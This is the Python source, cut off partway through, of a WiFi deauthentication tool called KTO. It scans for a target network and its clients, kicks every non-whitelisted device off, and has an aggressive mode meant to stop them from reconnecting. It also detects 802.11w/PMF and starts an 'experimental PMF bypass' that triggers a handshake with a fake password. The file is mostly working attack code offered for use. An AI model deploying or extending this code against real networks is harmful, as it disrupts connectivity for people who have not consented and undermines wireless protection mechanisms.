#!/usr/bin/env python3
"""
KTO — Kick Them Out  v2.1.7
WiFi deauthentication tool with experimental PMF bypass (WPA2+PMF only).

Kicks all connected devices from a target network, except whitelisted ones.
Supports threaded aggressive mode: scan and deauth run in parallel so clients
never get a breathing window to reconnect.

Requirements : scapy, aircrack-ng suite (airodump-ng, aireplay-ng, airmon-ng), wpa_supplicant
Usage        : sudo python3 kto.py -i wlan0 -t "MyNetwork" [options]

"""

VERSION = "2.1.7"   # keep this in sync with github releases

import argparse
import os
import re
import struct
import sys
import subprocess
import time
import signal
import shutil
import tempfile
import threading
from pathlib import Path
from collections import defaultdict
from datetime import datetime

# ── Scapy ──────────────────────────────────────────────────────────────────
try:
    from scapy.all import sendp, conf, EAPOL, Raw, sniff, MANUFDB
    from scapy.layers.dot11 import RadioTap, Dot11, Dot11Deauth
except ImportError:
    print("[-] scapy not found.  pip install scapy")
    sys.exit(1)


# ── Update check ─────────────────────────────────────────────────────────────

def _check_update():
    # runs in background so startup isn't slowed down
    try:
        import urllib.request, json
        url = "https://api.github.com/repos/Ymsniper/KTO/releases/latest"
        with urllib.request.urlopen(url, timeout=4) as r:
            latest = json.loads(r.read())["tag_name"].lstrip("v")
        if latest != VERSION:
            warn(f"Update available: v{latest}  →  github.com/Ymsniper/KTO")
    except Exception:
        pass  # offline, rate limited, no releases yet


# ── Terminal colors ─────────────────────────────────────────────────────────
class C:
    RED     = "\033[91m"
    GREEN   = "\033[92m"
    YELLOW  = "\033[93m"
    CYAN    = "\033[96m"
    BOLD    = "\033[1m"
    DIM     = "\033[2m"
    RESET   = "\033[0m"

_log_lock = threading.Lock()

def _ts() -> str:
    return datetime.now().strftime("%H:%M:%S")

def info(msg):
    with _log_lock:
        print(f"{C.DIM}{_ts()}{C.RESET}  {C.CYAN}[*]{C.RESET} {msg}")

def good(msg):
    with _log_lock:
        print(f"{C.DIM}{_ts()}{C.RESET}  {C.GREEN}[+]{C.RESET} {msg}")

def warn(msg):
    with _log_lock:
        print(f"{C.DIM}{_ts()}{C.RESET}  {C.YELLOW}[~]{C.RESET} {msg}")

def bad(msg):
    with _log_lock:
        print(f"{C.DIM}{_ts()}{C.RESET}  {C.RED}[-]{C.RESET} {msg}")

def kick(msg):
    with _log_lock:
        print(f"{C.DIM}{_ts()}{C.RESET}  {C.RED}{C.BOLD}[!]{C.RESET} {msg}")


manufdb = MANUFDB
MAC_RE = re.compile(r'^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$')


def oui_vendor(mac: str) -> str:
    try:
        if int(mac.replace(":", "")[:2], 16) & 0x02:
            return ""
    except Exception:
        return ""
    try:
        result = manufdb.lookup(mac)
        if result is None:
            return ""
        name = result[0] or ""
        return "" if name.upper() == mac.upper() else name
    except Exception:
        return ""

def vendor_tag(mac: str) -> str:
    v = oui_vendor(mac)
    return f" {C.DIM}({v}){C.RESET}" if v else ""

def normalize_mac(mac: str) -> str:
    return mac.upper().strip()

def validate_mac(mac: str) -> bool:
    return bool(MAC_RE.match(mac))


# ── System helpers ──────────────────────────────────────────────────────────

def check_root():
    if os.geteuid() != 0:
        bad("Must be run as root. Use sudo.")
        sys.exit(1)

def check_dependency(tool: str):
    if not shutil.which(tool):
        bad(f"Required tool not found: {tool}")
        bad("  sudo apt install aircrack-ng")
        sys.exit(1)

def set_channel(interface: str, channel: int):
    try:
        subprocess.run(
            ["iw", interface, "channel", str(channel)],
            check=True, capture_output=True,
        )
        good(f"Channel locked to {channel}")
    except subprocess.CalledProcessError as e:
        warn(f"Could not lock channel {channel}: {e.stderr.decode().strip()}")


def _wpa_socket_exists(iface: str) -> bool:
    """Return True if a wpa_supplicant control socket exists for iface."""
    for directory in ("/var/run/wpa_supplicant", "/run/wpa_supplicant"):
        if os.path.exists(os.path.join(directory, iface)):
            return True
    return False


def _kill_iface_procs(iface: str):
    """
    Release only the target interface from NetworkManager/wpa_supplicant.
    Does NOT touch any other wireless interface (e.g. wlan1).
    """
    # 1. Tell NM to stop managing just this interface.
    #    Wrapped individually — a slow/absent nmcli must not block the rest.
    if shutil.which("nmcli"):
        for nm_cmd in (
            ["nmcli", "device", "disconnect", iface],
            ["nmcli", "device", "set", iface, "managed", "no"],
        ):
            try:
                subprocess.run(nm_cmd, capture_output=True, check=False, timeout=5)
            except subprocess.TimeoutExpired:
                pass   # nmcli stalled — keep going

    # 2. Gracefully terminate wpa_supplicant for this interface.
    #    wpa_cli will block indefinitely if there is no control socket for
    #    the interface, so we check the socket path first.
    if shutil.which("wpa_cli") and _wpa_socket_exists(iface):
        try:
            subprocess.run(["wpa_cli", "-i", iface, "terminate"],
                           capture_output=True, check=False, timeout=3)
            time.sleep(0.2)
        except subprocess.TimeoutExpired:
            pass   # socket existed but wpa_supplicant didn't respond — fall through

    # 3. pkill scoped to this interface name — catches any wpa_supplicant
    #    not reachable via the control socket (e.g. started without -s flag).
    try:
        subprocess.run(["pkill", "-f", f"wpa_supplicant.*[- ]{iface}([^a-z0-9]|$)"],
                       capture_output=True, check=False, timeout=3)
    except subprocess.TimeoutExpired:
        pass

    # 4. dhclient bound to this interface only.
    try:
        subprocess.run(["pkill", "-f", f"dhclient.*{iface}"],
                       capture_output=True, check=False, timeout=3)
    except subprocess.TimeoutExpired:
        pass

    time.sleep(0.2)


def _restore_iface_to_nm(iface: str):
    """
    Hand a single interface back to NetworkManager.
    Avoids restarting the whole NM daemon (which would reconnect every iface).
    """
    if shutil.which("nmcli"):
        subprocess.run(["nmcli", "device", "set", iface, "managed", "yes"],
                       capture_output=True, check=False, timeout=5)
        subprocess.run(["nmcli", "device", "connect", iface],
                       capture_output=True, check=False, timeout=10)
    else:
        # No nmcli — just bring the interface up and let NM notice
        subprocess.run(["ip", "link", "set", iface, "up"],
                       capture_output=True, check=False)


def _rfkill_unblock_iface(iface: str):
    """
    Unblock rfkill for only the physical radio that backs `iface`.
    Falls back to 'rfkill unblock wifi' if the phy can't be resolved
    (still avoids 'rfkill unblock all' which would affect BT etc.).
    """
    import glob
    try:
        # Resolve iface → phy → rfkill index via sysfs
        phy_link = f"/sys/class/net/{iface}/phy80211"
        if os.path.exists(phy_link):
            phy_name = os.path.basename(os.readlink(phy_link))
            pattern  = f"/sys/class/ieee80211/{phy_name}/rfkill*"
            for rfk_path in glob.glob(pattern):
                rfk_idx = os.path.basename(rfk_path).replace("rfkill", "")
                subprocess.run(["rfkill", "unblock", rfk_idx],
                               capture_output=True, timeout=3)
                return  # done — only this radio
    except Exception:
        pass
    # Fallback: only wifi class (safe — doesn't touch BT or other radios)
    subprocess.run(["rfkill", "unblock", "wifi"], capture_output=True, timeout=3)


def _get_phy_for_iface(iface: str) -> str | None:
    """Return the phy name backing iface (e.g. 'phy0'), or None."""
    try:
        link = f"/sys/class/net/{iface}/phy80211"
        if os.path.exists(link):
            return os.path.basename(os.readlink(link))
    except Exception:
        pass
    try:
        out = subprocess.run(["iw", "dev", iface, "info"],
                             capture_output=True, text=True, timeout=3).stdout
        m = re.search(r'wiphy\s+(\d+)', out)
        if m:
            return f"phy{m.group(1)}"
    except Exception:
        pass
    return None


def _list_monitor_ifaces() -> set:
    try:
        out = subprocess.run(["iw", "dev"], capture_output=True, text=True, timeout=4).stdout
        ifaces = set()
        current = None
        for line in out.splitlines():
            line = line.strip()
            m = re.match(r'Interface\s+(\S+)', line)
            if m:
                current = m.group(1)
            if current and re.match(r'type\s+monitor', line, re.I):
                ifaces.add(current)
        return ifaces
    except Exception:
        return set()


def enable_monitor_mode(iface: str) -> str:
    info(f"Enabling monitor mode on {iface}…")
    before = _list_monitor_ifaces()
    # Release only the target interface — never touch other wireless interfaces
    _kill_iface_procs(iface)
    subprocess.run(["airmon-ng", "start", iface], capture_output=True, text=True)
    time.sleep(0.5)
    after = _list_monitor_ifaces()
    new_ifaces = after - before
    if new_ifaces:
        mon = sorted(new_ifaces)[0]
        good(f"Monitor interface: {mon}")
        return mon
    # some drivers switch the same interface to monitor type instead of creating a new one
    if iface in after:
        good(f"Monitor interface: {iface}")
        return iface
    mon = iface + "mon"
    warn(f"Could not detect monitor interface — assuming {mon}")
    return mon

def _find_usb_sysfs_path(iface: str) -> str | None:
    """
    Walk sysfs upward from the interface's device node until we hit the USB
    device directory (identified by the presence of 'idVendor').
    Returns None for PCIe/SDIO adapters where USB reset makes no sense.
    """
    candidates: list[str] = [f"/sys/class/net/{iface}/device"]
    phy = _get_phy_for_iface(iface)
    if phy:
        candidates.append(f"/sys/class/ieee80211/{phy}/device")
    for base in candidates:
        if not os.path.exists(base):
            continue
        try:
            path = os.path.realpath(base)
            while path and path != "/" and len(path) > 4:
                if os.path.exists(os.path.join(path, "idVendor")):
                    return path
                path = os.path.dirname(path)
        except Exception:
            pass
    return None


def _usb_reset_iface(usb_path: str):
    """
    Toggle the USB port's 'authorized' attribute 0 → 1.
    This forces the host controller to do a full hardware reset and
    re-enumerate the device — equivalent to physically unplugging and
    re-plugging the adapter, but without removing it from the port.
    """
    auth = os.path.join(usb_path, "authorized")
    try:
        with open(auth, "w") as f:
            f.write("0\n")
        time.sleep(0.5)
        with open(auth, "w") as f:
            f.write("1\n")
        good("USB port reset triggered — adapter re-enumerating…")
    except PermissionError:
        warn("USB reset requires root — are you running with sudo?")
    except Exception as e:
        warn(f"USB reset error: {e}")


def _wait_for_iface(iface: str, timeout: float = 15.0) -> bool:
    """Poll sysfs until the interface re-appears (post USB re-enumeration)."""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if os.path.exists(f"/sys/class/net/{iface}"):
            time.sleep(1.5)   # let the driver finish its init sequence
            return True
        time.sleep(0.5)
    return False


def disable_monitor_mode(mon_iface: str, base_iface: str | None = None):
    info(f"Restoring {mon_iface} to managed mode…")

    if base_iface is None:
        base_iface = mon_iface[:-3] if mon_iface.endswith("mon") else mon_iface

    # Resolve both before we touch anything — sysfs entries disappear after del
    phy      = _get_phy_for_iface(mon_iface)
    usb_path = _find_usb_sysfs_path(mon_iface) or _find_usb_sysfs_path(base_iface)

    # ── Stage 1: airmon-ng stop ───────────────────────────────────────────────
    # This is the proper inverse of airmon-ng start: it tears down the monitor
    # VIF, quiesces the driver, and recreates the managed interface for us.
    if shutil.which("airmon-ng"):
        try:
            r = subprocess.run(["airmon-ng", "stop", mon_iface],
                               capture_output=True, check=False, timeout=12)
            if r.returncode == 0:
                good(f"airmon-ng stopped {mon_iface} ✓")
                _restore_iface_to_nm(base_iface)
                return
            warn(f"airmon-ng stop exited {r.returncode} — escalating…")
        except subprocess.TimeoutExpired:
            warn(f"airmon-ng stop {mon_iface} timed out — escalating…")

    # ── Stage 2: USB reset (adapter wedged after heavy TX) ───────────────────
    # After dozens of burst cycles the kernel driver can lock up entirely —
    # even ip-link-down hangs.  A USB re-enumeration is equivalent to a
    # physical unplug/replug: the driver is torn down cleanly by the USB stack,
    # the adapter comes back fresh in managed mode, and NM picks it up.
    if usb_path:
        info(f"Adapter wedged — USB reset via {usb_path}")
        _usb_reset_iface(usb_path)
        if _wait_for_iface(base_iface, timeout=15):
            good(f"{base_iface} back online after USB reset ✓")
            _restore_iface_to_nm(base_iface)
        else:
            warn(f"{base_iface} did not re-appear within 15 s — unplug and replug manually")
        return

    # ── Stage 3: plain iw del + managed rebuild (PCIe / no USB path) ─────────
    try:
        subprocess.run(["iw", "dev", mon_iface, "del"],
                       capture_output=True, check=False, timeout=10)
    except subprocess.TimeoutExpired:
        warn(f"iw dev {mon_iface} del timed out — adapter may need manual reset")
        return

    time.sleep(0.3)

    if phy:
        subprocess.run(["iw", "dev", base_iface, "del"],
                       capture_output=True, check=False, timeout=4)
        try:
            subprocess.run(["iw", "phy", phy, "interface", "add",
                            base_iface, "type", "managed"],
                           capture_output=True, check=False, timeout=6)
            subprocess.run(["ip", "link", "set", base_iface, "up"],
                           capture_output=True, check=False, timeout=4)
        except subprocess.TimeoutExpired:
            warn(f"Managed interface recreation timed out for {base_iface}")
    else:
        warn(f"Could not resolve phy for {mon_iface} — {base_iface} may need manual restore")

    _restore_iface_to_nm(base_iface)


def get_iface_mac(iface: str) -> str | None:
    """Read the permanent MAC address of a network interface."""
    try:
        path = f"/sys/class/net/{iface}/address"
        with open(path, "r") as f:
            return f.read().strip().upper()
    except Exception:
        return None


# ── Core ────────────────────────────────────────────────────────────────────

class KTO:
    def __init__(
        self,
        interface: str,
        ssid: str,
        whitelist: set[str],
        channel: int | None,
        deauth_count: int,
        interval: float,
        scan_duration: float,
        deauth_delay: float,        # per-client delay in aggressive mode
        broadcast: bool,
        use_aireplay: bool,
        aggressive: bool,
        scan_only: bool,
        auto_monitor: bool,
        auto_bssid: bool,           # auto-pick strongest when SSID has multiple APs
        reason: int,                # 802.11 deauth reason code
        log_file: str | None,       # path to save kick log, None = disabled
        live_table: bool,           # live client table (clears screen), off by default
        no_bypass: bool = False,    # disable experimental PMF bypass
    ):
        self.interface     = interface
        self.ssid          = ssid
        self.whitelist     = whitelist
        self.channel       = channel
        self.deauth_count  = deauth_count
        self.interval      = interval
        self.scan_duration = scan_duration
        self.deauth_delay  = deauth_delay
        self.broadcast     = broadcast
        self.use_aireplay  = use_aireplay
        self.aggressive    = aggressive
        self.scan_only     = scan_only
        self.auto_monitor  = auto_monitor
        self.auto_bssid    = auto_bssid
        self.reason        = reason
        self.live_table    = live_table
        self.no_bypass     = no_bypass

        # open log file if given — append so re-runs don't overwrite old sessions
        self._log_fh = None
        if log_file:
            self._log_fh = open(log_file, "a")
            self._log_fh.write(f"\n# session started {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")

        # PMF bypass state (WPA2+PMF only)
        self.pmf_bypass       = False
        self.passive_bypass   = False
        self.ap_key_info      = None     # Key Info from AP's actual Msg1
        self.ap_replay_ctr    = 0
        self.is_wpa3          = False    # SAE AKM present → skip bypass
        self.has_transition   = False

        self.target_bssid: str | None   = None
        self.target_channel: int | None = channel
        self._mon_created: bool         = False
        self._base_iface: str | None    = None   # original iface before monitor rename

        # Thread-shared state
        self._clients: set[str]      = set()
        self._clients_lock           = threading.Lock()
        self._seen: set[str]         = set()

        # stats has its own lock so the signal handler
        # can read it safely while _deauth_loop is writing it
        self._stats: dict[str, int]  = defaultdict(int)
        self._stats_lock             = threading.Lock()

        self._running                = threading.Event()
        self._running.set()
        self._deauth_thread: threading.Thread | None = None   # joined on exit

        self._tmpdir = tempfile.mkdtemp(prefix="kto_")
        conf.iface   = interface
        signal.signal(signal.SIGINT, self._graceful_exit)

    # ── Cleanup ─────────────────────────────────────────────────────────────

    def _close_scapy_sockets(self):
        try:
            if hasattr(conf, "L2socket") and conf.L2socket is not None:
                try:
                    conf.L2socket.close()
                except Exception:
                    pass
                conf.L2socket = None
            conf.iface = ""
        except Exception:
            pass

    def _cleanup(self):
        try:
            shutil.rmtree(self._tmpdir, ignore_errors=True)
        except Exception:
            pass

        try:
            mon = self.interface
            if shutil.which("wpa_cli") and _wpa_socket_exists(mon):
                subprocess.run(["wpa_cli", "-i", mon, "terminate"],
                               capture_output=True, check=False, timeout=3)
                time.sleep(0.2)
            subprocess.run(["pkill", "-f", f"wpa_supplicant.*[- ]{mon}([^a-z0-9]|$)"],
                           capture_output=True, check=False, timeout=3)
        except Exception:
            pass

        if self._mon_created and self.auto_monitor:
            try:
                disable_monitor_mode(self.interface, base_iface=self._base_iface)
            except Exception:
                pass

        if self._log_fh:
            try:
                self._log_fh.write(f"# session ended   {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                self._log_fh.close()
            except Exception:
                pass

    def _graceful_exit(self, sig, frame):
        try:
            print()
            self._running.clear()
            # Wait for the deauth thread to finish its current sendp burst.
            # Without this, sendp holds an open raw socket on wlan1mon while
            # disable_monitor_mode tries to delete the interface → kernel wedge.
            if self._deauth_thread and self._deauth_thread.is_alive():
                self._deauth_thread.join(timeout=6.0)
            time.sleep(0.3)   # let airodump-ng flush too
            info("Stopping KTO.")
            with self._stats_lock:
                stats_copy = dict(self._stats)
            if stats_copy:
                info("Session summary:")
                header = f"    {'MAC':<20} {'Vendor':<12} {'Bursts':>6}"
                print(f"{C.DIM}{header}{C.RESET}")
                print(f"{C.DIM}    {'-'*42}{C.RESET}")
                for mac, count in sorted(stats_copy.items(), key=lambda x: -x[1]):
                    vendor = oui_vendor(mac) or "—"
                    print(f"    {C.BOLD}{mac:<20}{C.RESET} {C.DIM}{vendor:<12}{C.RESET} {C.YELLOW}{count:>6}{C.RESET}")
        finally:
            self._close_scapy_sockets()
            self._cleanup()
            sys.exit(0)

    # ── airodump-ng wrapper ──────────────────────────────────────────────────

    def _run_airodump(self, extra_args: list[str], duration: float) -> Path:
        out_base = Path(self._tmpdir) / "scan"
        for f in Path(self._tmpdir).glob("scan*"):
            f.unlink(missing_ok=True)

        proc = subprocess.Popen(
            ["airodump-ng", "--output-format", "csv", "-w", str(out_base)]
            + extra_args + [self.interface],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        deadline = time.monotonic() + duration
        # (supports non-integer scan_duration, and bails early on stop)
        while time.monotonic() < deadline and self._running.is_set():
            time.sleep(0.25)
        proc.terminate()
        proc.wait()
        return out_base

    # ── RSN / PMF detection via beacon sniff ─────────────────────────────────

    def _beacon_pmf_check(self, bssid: str) -> bool:
        # airodump CSV auth field only shows SAE/OWE — misses WPA2-PSK+PMF.
        # this reads the RSN IE caps bits directly from a beacon frame so we
        # catch PMF regardless of auth type.
        # Also detects WPA3/SAE so we can disable bypass for those networks.
        from scapy.all import Dot11Beacon, Dot11Elt, sniff
        target = bssid.upper()
        found  = {"pmf": False, "is_wpa3": False, "transition": False}

        def _check(pkt):
            if not pkt.haslayer(Dot11Beacon):
                return
            if not pkt[Dot11].addr2 or pkt[Dot11].addr2.upper() != target:
                return
            elt = pkt[Dot11Elt]
            while elt:
                if elt.ID == 48 and elt.len >= 4:   # RSN IE
                    try:
                        b      = bytes(elt.info)
                        offset = 2 + 4              # skip version + group cipher
                        pc     = int.from_bytes(b[offset:offset+2], "little")
                        offset += 2 + pc * 4        # skip pairwise list
                        ac     = int.from_bytes(b[offset:offset+2], "little")
                        offset += 2  # skip AKM count; iterate suites manually
                        akm_types: set[int] = set()
                        for _ in range(ac):
                            if offset + 4 <= len(b):
                                oui   = b[offset:offset+3]
                                suite = b[offset+3]
                                if oui == bytes([0x00, 0x0f, 0xac]):
                                    akm_types.add(suite)
                            offset += 4
                        has_sae = bool(akm_types & {8, 9})      # SAE / FT-SAE
                        has_psk = bool(akm_types & {2, 4, 6})   # PSK / FT-PSK
                        found["is_wpa3"]    = has_sae
                        found["transition"] = has_sae and has_psk
                        if offset + 2 <= len(b):
                            caps = int.from_bytes(b[offset:offset+2], "little")
                            if caps & 0x00C0:       # bit6=MFPC, bit7=MFPR
                                found["pmf"] = True
                    except Exception:
                        pass
                    return
                try:
                    elt = elt.payload
                    if not isinstance(elt, Dot11Elt):
                        break
                except Exception:
                    break

        try:
            time.sleep(0.3)   # let driver settle on the locked channel first
            sniff(
                iface=self.interface,
                lfilter=lambda p: p.haslayer(Dot11Beacon),
                prn=_check,
                stop_filter=lambda p: found["pmf"] or found["is_wpa3"],
                timeout=6,
                store=False,
            )
        except Exception:
            pass

        self.is_wpa3       = found["is_wpa3"]
        self.has_transition = found["transition"]
        return found["pmf"]

    # ── Target discovery ─────────────────────────────────────────────────────

    # parse the AP section of an airodump CSV and return all matching rows
    # as a list of dicts so find_target can handle multi-AP SSIDs.
    def _parse_ap_csv(self, csv_file: Path) -> list[dict]:
        results = []
        if not csv_file.exists():
            return results
        with csv_file.open(errors="replace") as f:
            for line in f:
                parts = [p.strip() for p in line.split(",")]
                if len(parts) < 14:
                    continue
                bssid = parts[0]
                chan  = parts[3]
                # column 8 = Privacy (e.g. "WPA2"), column 14 = ESSID
                # airodump CSV: BSSID, First time seen, Last time seen, channel,
                #   Speed, Privacy, Cipher, Authentication, Power, # beacons,
                #   # IV, LAN IP, ID-length, ESSID, Key
                privacy = parts[5] if len(parts) > 5 else ""
                power   = parts[8] if len(parts) > 8 else "-100"
                essid   = parts[13] if len(parts) > 13 else ""
                # detect MFPR/MFPC flags in the Authentication column
                auth    = parts[7] if len(parts) > 7 else ""
                pmf     = "MGT" in auth or "OWE" in auth or "SAE" in auth
                if ":" in bssid and essid == self.ssid:
                    try:
                        pwr = int(power)
                    except ValueError:
                        pwr = -100
                    try:
                        ch = int(chan)
                    except ValueError:
                        ch = None
                    results.append({
                        "bssid":   normalize_mac(bssid),
                        "channel": ch,
                        "power":   pwr,
                        "privacy": privacy,
                        "pmf":     pmf,
                    })
        return results

    def find_target(self) -> bool:
        info(f"Scanning for SSID: {C.BOLD}{self.ssid}{C.RESET}  ({self.scan_duration:.0f} s)…")
        out_base = self._run_airodump(
            ["--essid", self.ssid],
            duration=self.scan_duration,
        )
        csv_file = Path(str(out_base) + "-01.csv")

        if not csv_file.exists():
            bad("airodump-ng produced no output. Is the interface in monitor mode?")
            return False

        matches = self._parse_ap_csv(csv_file)

        if not matches:
            bad(f"SSID '{self.ssid}' not found in scan window.")
            return False

        # multi-AP handling
        if len(matches) == 1 or self.auto_bssid:
            # auto-pick: strongest signal (least negative power value)
            chosen = max(matches, key=lambda r: r["power"])
            if len(matches) > 1:
                warn(
                    f"{len(matches)} APs share SSID '{self.ssid}'. "
                    f"Auto-selecting strongest signal (use --bssid to override)."
                )
        else:
            print()
            info(f"Multiple APs found for SSID '{self.ssid}':")
            for i, r in enumerate(matches, 1):
                pmf_tag = f"  {C.RED}[PMF]{C.RESET}" if r["pmf"] else ""
                print(
                    f"  [{i}] {C.BOLD}{r['bssid']}{C.RESET}"
                    f"  ch {r['channel']}"
                    f"  pwr {r['power']} dBm"
                    f"  {r['privacy']}"
                    f"{pmf_tag}"
                )
            print()
            while True:
                try:
                    idx = int(input(f"  Select AP [1-{len(matches)}]: ")) - 1
                    if 0 <= idx < len(matches):
                        chosen = matches[idx]
                        break
                except (ValueError, KeyboardInterrupt):
                    pass
                warn("Invalid selection, try again.")

        self.target_bssid   = chosen["bssid"]
        if not self.target_channel:
            self.target_channel = chosen["channel"]

        # lock channel before beacon sniff so we actually hear the AP
        if self.target_channel:
            try:
                subprocess.run(
                    ["iw", "dev", self.interface, "set", "channel", str(self.target_channel)],
                    capture_output=True, timeout=5,
                )
            except Exception:
                pass

        # CSV auth field only catches SAE/OWE — misses WPA2-PSK+PMF.
        # run a beacon sniff to read RSN IE caps bits directly if CSV missed it.
        if not chosen.get("pmf"):
            info("Checking RSN IE for PMF (802.11w)…")
            chosen["pmf"] = self._beacon_pmf_check(chosen["bssid"])

        # Fallback: if CSV privacy says WPA3/SAE, force WPA3 detection
        # so we never trigger the bypass on a WPA3-capable AP.
        privacy_upper = chosen.get("privacy", "").upper()
        if "WPA3" in privacy_upper or "SAE" in privacy_upper:
            self.is_wpa3 = True
            self.has_transition = "WPA2" in privacy_upper  # best guess

        wpa3_tag = ""
        if self.is_wpa3:
            wpa3_tag = (f"  {C.CYAN}[WPA3-Transition]{C.RESET}" if self.has_transition
                        else f"  {C.CYAN}[WPA3-SAE]{C.RESET}")

        good(
            f"Target  {C.BOLD}{self.ssid}{C.RESET}"
            f"  BSSID {self.target_bssid}"
            f"  ch {self.target_channel}"
            f"  {chosen['privacy']}"
            + wpa3_tag
            + (f"  {C.RED}[PMF]{C.RESET}" if chosen["pmf"] else "")
        )

        # PMF warning and bypass decision
        if chosen["pmf"]:
            warn(
                f"{C.YELLOW}{C.BOLD}PMF/MFP detected on this AP.{C.RESET}"
                f" 802.11w-capable clients will ignore unprotected deauth frames."
            )
            if self.no_bypass:
                warn("--no-bypass set: treating PMF network as standard WiFi. PMF clients will drop unsigned deauths.")
            elif self.is_wpa3:
                # WPA3/SAE – bypass not supported
                warn(
                    "WPA3 (SAE) detected — PMF bypass only supports WPA2+PMF. "
                    "Falling back to standard deauth."
                )
            else:
                # WPA2+PMF – enable wrong‑password extraction
                info("WPA2+PMF detected. Enabling experimental wrong‑password EAPOL extraction…")
                self.pmf_bypass = True

        return True

    # ── Client discovery ─────────────────────────────────────────────────────

    def _scan_clients_once(self) -> set[str]:
        # (cont.): uses self.scan_duration instead of hardcoded 8
        out_base = self._run_airodump(
            ["--bssid", self.target_bssid, "-c", str(self.target_channel or 6)],
            duration=self.scan_duration,
        )
        csv_file = Path(str(out_base) + "-01.csv")
        found: set[str] = set()

        if not csv_file.exists():
            return found

        in_clients = False
        with csv_file.open(errors="replace") as f:
            for line in f:
                if "Station MAC" in line:
                    in_clients = True
                    continue
                if not in_clients:
                    continue
                parts = [p.strip() for p in line.split(",")]
                if len(parts) < 6:
                    continue
                mac   = normalize_mac(parts[0])
                assoc = normalize_mac(parts[5]) if len(parts) > 5 else ""
                if (
                    validate_mac(mac)
                    and mac != self.target_bssid
                    and assoc == self.target_bssid
                ):
                    found.add(mac)
        return found

    # ── PMF bypass: wrong‑password EAPOL extraction (WPA2+PMF only) ────────

    def _perform_wrong_pass_eapol_extract(self) -> bool:
        """Capture EAPOL Msg1 from the AP using a fake PSK (WPA2+PMF only)."""
        import random, string

        fake_pw = "".join(random.choices(string.ascii_letters + string.digits, k=12))
        info("Wrong‑password EAPOL extraction: triggering handshake with fake PSK…")

        mon_iface     = self.interface
        managed_iface = None
        managed_via   = None   # "vif_add" | "base_iface" | "type_flip"

        phy = _get_phy_for_iface(mon_iface)

        # preferred: add a managed VIF alongside the monitor VIF
        if phy:
            tmp = "kto0"
            subprocess.run(["iw", "dev", tmp, "del"],
                           capture_output=True, check=False, timeout=3)
            r = subprocess.run(
                ["iw", "phy", phy, "interface", "add", tmp, "type", "managed"],
                capture_output=True, text=True, timeout=5,
            )
            if r.returncode == 0:
                _rfkill_unblock_iface(tmp)
                try:
                    subprocess.run(["ip", "link", "set", tmp, "up"],
                                   capture_output=True, timeout=5)
                except subprocess.TimeoutExpired:
                    warn("ip link set kto0 up timed out — trying next strategy…")
                    subprocess.run(["iw", "dev", tmp, "del"],
                                   capture_output=True, check=False, timeout=3)
                else:
                    managed_iface = tmp
                    managed_via   = "vif_add"
                    good(f"Created managed VIF {tmp} alongside {mon_iface} ✓")
            else:
                warn(f"iw phy interface add failed ({r.stderr.strip() or r.stdout.strip()})")

        # fallback: stop airmon-ng, use base iface, restart after
        if managed_iface is None and self._base_iface and self._base_iface != mon_iface:
            info(f"Removing monitor VIF temporarily; using {self._base_iface}…")
            phy_b = _get_phy_for_iface(mon_iface)
            try:
                subprocess.run(["iw", "dev", mon_iface, "del"],
                               capture_output=True, check=False, timeout=6)
            except subprocess.TimeoutExpired:
                warn(f"iw dev {mon_iface} del timed out — aborting PMF bypass.")
                return False
            time.sleep(0.3)
            if phy_b:
                subprocess.run(["iw", "dev", self._base_iface, "del"],
                               capture_output=True, check=False, timeout=4)
                subprocess.run(["iw", "phy", phy_b, "interface", "add",
                                self._base_iface, "type", "managed"],
                               capture_output=True, check=False, timeout=6)
            _rfkill_unblock_iface(self._base_iface)
            try:
                subprocess.run(["ip", "link", "set", self._base_iface, "up"],
                               capture_output=True, timeout=5)
            except subprocess.TimeoutExpired:
                warn(f"ip link set {self._base_iface} up timed out — aborting PMF bypass.")
                return False
            managed_iface = self._base_iface
            managed_via   = "base_iface"

        # last resort: in-place type flip
        if managed_iface is None:
            warn("Falling back to in-place type flip — pass --auto-monitor to avoid this.")
            info(f"Switching {mon_iface} to managed…")
            _rfkill_unblock_iface(mon_iface)
            try:
                subprocess.run(["ip", "link", "set", mon_iface, "down"],
                               capture_output=True, timeout=4)
                time.sleep(0.3)
                r = subprocess.run(["iw", mon_iface, "set", "type", "managed"],
                                   capture_output=True, text=True, timeout=4)
                if r.returncode != 0:
                    warn("iw set type managed failed — trying iwconfig fallback…")
                    subprocess.run(["iwconfig", mon_iface, "mode", "managed"],
                                   capture_output=True, timeout=4)
                subprocess.run(["ip", "link", "set", mon_iface, "up"],
                               capture_output=True, timeout=6)
            except subprocess.TimeoutExpired:
                bad("Driver hung on type flip — aborting PMF bypass.")
                return False
            time.sleep(0.8)
            managed_iface = mon_iface
            managed_via   = "type_flip"

        chk = subprocess.run(["iw", "dev", managed_iface, "info"],
                              capture_output=True, text=True, timeout=3).stdout
        if "type managed" not in chk:
            bad(f"Managed mode verification failed on {managed_iface} — aborting PMF bypass.")
            self._restore_monitor_after_pmf(managed_iface, managed_via)
            return False
        good(f"{managed_iface} is managed ✓")

        if shutil.which("wpa_cli") and _wpa_socket_exists(managed_iface):
            subprocess.run(["wpa_cli", "-i", managed_iface, "terminate"],
                           capture_output=True, check=False, timeout=3)
            time.sleep(0.2)
        subprocess.run(
            ["pkill", "-f", f"wpa_supplicant.*[- ]{managed_iface}([^a-z0-9]|$)"],
            capture_output=True, check=False,
        )
        subprocess.run(["rm", "-f", f"/var/run/wpa_supplicant/{managed_iface}"],
                       capture_output=True, timeout=2)
        time.sleep(0.3)

        wpa_conf_content = (
            "ctrl_interface=/var/run/wpa_supplicant\n"
            "network={\n"
            f'    ssid="{self.ssid}"\n'
            f'    psk="{fake_pw}"\n'
            "    key_mgmt=WPA-PSK\n"
            "    proto=RSN WPA\n"
            "    pairwise=CCMP TKIP\n"
            "    group=CCMP TKIP\n"
            "    ieee80211w=1\n"
            "}\n"
        )

        wpa_conf_path = None
        wpas_proc     = None
        success       = False

        try:
            with tempfile.NamedTemporaryFile(mode="w", suffix=".conf",
                                            delete=False, prefix="kto_wp_") as tf:
                tf.write(wpa_conf_content)
                wpa_conf_path = tf.name

            for attempt in range(1, 4):   # up to 3 tries
                info(f"Wrong‑pass EAPOL: attempt {attempt}/3…")
                wpas_log = tempfile.mktemp(prefix="kto_wp_", suffix=".log")
                wpas_proc = subprocess.Popen(
